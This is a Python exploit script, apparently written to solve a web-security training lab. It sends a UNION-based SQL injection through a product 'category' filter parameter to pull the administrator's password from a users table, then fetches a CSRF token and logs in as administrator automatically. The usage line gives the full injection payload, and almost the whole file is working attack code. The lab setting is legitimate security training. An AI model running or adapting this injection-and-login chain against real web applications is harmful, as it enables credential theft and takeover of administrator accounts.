import requests
import sys
import urllib3
import re
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 需要 Burp 抓包时打开；不抓包时注释掉
# proxies = {
#     "http": "http://127.0.0.1:8080",
#     "https": "http://127.0.0.1:8080"
# }

def get_admin_password(s, base_url, payload):
    target_url = base_url.rstrip("/") + "/filter"
    params = {"category": payload}
    r = s.get(target_url, params=params, verify=False, timeout=20)
    print("[*] 状态码:", r.status_code)
    if r.status_code != 200 or "Internal Server Error" in r.text:
        return None
      
    # 从商品区提取 <th>administrator</th><td>密码</td>
  
    main = r.text.split('<section class="maincontainer">')[-1]
    m = re.search(r"<th>administrator</th>\s*<td>(.*?)</td>", main, re.S)
    if m:
        return m.group(1).strip()
    return None
def login_as_admin(s, base_url, admin_password):
    login_url = base_url.rstrip("/") + "/login"

    # 1. GET /login 拿 csrf
  
    r = s.get(login_url, verify=False, timeout=20)
    soup = BeautifulSoup(r.text, "html.parser")
    csrf_input = soup.find("input", {"name": "csrf"})
    if not csrf_input:
        print("[-] 没找到 csrf")
        return False
    csrf = csrf_input["value"]

    # 2. POST /login
  
    data = {
        "csrf": csrf,
        "username": "administrator",
        "password": admin_password
    }
    r = s.post(login_url, data=data, verify=False, timeout=20)
    if "Your username is: administrator" in r.text or "widgetcontainer-lab-status is-solved" in r.text:
        return True
    return False
if __name__ == "__main__":
    try:
        base_url = sys.argv[1]
        payload = sys.argv[2]
    except IndexError:
        print(f"[-] Usage: {sys.argv[0]} <url> <payload>")
        print(f"[-] Example: {sys.argv[0]} https://xxxx.web-security-academy.net \"Pets' union select username_apifvp,password_hmnxto from users_qgbynq where username_apifvp='administrator'-- -\"")
        sys.exit(1)
    s = requests.Session()
    print("[*] 正在查询 administrator 密码...")
    admin_password = get_admin_password(s, base_url, payload)
    if not admin_password:
        print("[-] 注入失败，未提取到 administrator 密码。")
        sys.exit(1)
    print("[+] 提取到 administrator 密码:", admin_password)
    print("[*] 正在自动登录 administrator...")
    if login_as_admin(s, base_url, admin_password):
        print("[+] 登录成功，实验已 Solved。")
    else:
        print("[-] 登录失败。")





